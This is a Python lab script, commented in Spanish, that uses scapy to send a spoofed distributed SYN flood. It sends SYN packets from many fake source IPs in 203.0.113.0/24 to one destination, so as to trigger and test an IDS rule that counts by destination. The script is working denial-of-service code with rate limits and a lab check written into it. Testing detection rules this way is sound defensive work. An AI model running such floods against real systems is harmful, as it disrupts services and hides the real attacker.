#!/usr/bin/env python3
"""DDoS SYN distribuido (R4/R5): dispara "LOCAL DDoS SYN distribuido (por destino)" (sid 9000030).

Esa regla cuenta por DESTINO, no por origen (track by_dst): un solo atacante real no la distingue de un SYN
flood normal. Para probarla de verdad hacen falta varias IP de origen distintas atacando al MISMO destino: aqui
se simulan con IP spoofeadas, todas dentro de la red EXTERNA PROPIA (203.0.113.0/n), nunca de otra red ni de un
tercero. Esto demuestra el criterio de la rúbrica "Probabilidad de identificación correcta de la fuente": con
origenes spoofeados, bloquear por IP de origen (como hace R5 hoy) ya no aisla al atacante real, y es la prueba
pensada para mostrar esa limitación.

Se corre en vm-atacante, como root.

    sudo python3 ddos_distribuido.py --destino 10.0.0.40 --puerto 8001 --origenes 20
    sudo python3 ddos_distribuido.py --destino 10.0.0.40 --puerto 8001 --origenes 20 --dry-run
"""
import argparse
import ipaddress
import random

from _comun import limitar, requiere_scapy, validar_lab

PUERTOS_DE_SERVICIO = [80, 8001, 8002, 8003, 8101, 8102, 8103, 8104, 8105]
RED_PROPIA_SPOOF = ipaddress.ip_network("203.0.113.0/24")   # la red externa del propio laboratorio; nunca otra


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--destino", default="10.0.0.40")
    ap.add_argument("--puerto", type=int, default=8001, choices=PUERTOS_DE_SERVICIO)
    ap.add_argument("--origenes", type=int, default=20, help="cuantas IP de origen distintas simular (dentro de 203.0.113.0/24)")
    ap.add_argument("--paquetes-por-origen", type=int, default=10)
    ap.add_argument("--pps", type=int, default=100)
    ap.add_argument("--dry-run", action="store_true")
    a = ap.parse_args()

    if a.origenes < 2:
        ap.error("--origenes necesita al menos 2 (si no, es un SYN flood normal: usa syn_flood.py)")
    validar_lab(a.destino)
    total = a.origenes * a.paquetes_por_origen
    limitar(total, a.pps, nombre_count="--origenes * --paquetes-por-origen")

    hosts_disponibles = list(RED_PROPIA_SPOOF.hosts())
    if a.origenes > len(hosts_disponibles) - 10:   # deja margen: no tocar las IP reales (vm-atacante, gateway)
        ap.error(f"--origenes={a.origenes} es demasiado grande para {RED_PROPIA_SPOOF} sin pisar IP reales")
    origenes = random.sample(hosts_disponibles[10:], a.origenes)

    print(f"DDoS distribuido -> {a.destino}:{a.puerto}: {a.origenes} origenes x {a.paquetes_por_origen} paquetes "
          f"= {total} SYN a {a.pps} pps. Regla esperada: sid 9000030 (cuenta por destino).")
    if a.dry_run:
        print("origenes de ejemplo:", ", ".join(str(o) for o in origenes[:5]), "...")
        return

    scapy = requiere_scapy()
    scapy.conf.verb = 0
    paquetes = [scapy.IP(src=str(src), dst=a.destino)
                / scapy.TCP(sport=random.randint(20000, 60000), dport=a.puerto, flags="S",
                            seq=random.randint(0, 2**32 - 1))
                for src in origenes for _ in range(a.paquetes_por_origen)]
    random.shuffle(paquetes)
    scapy.send(paquetes, inter=1.0 / a.pps)
    print("listo.")


if __name__ == "__main__":
    main()
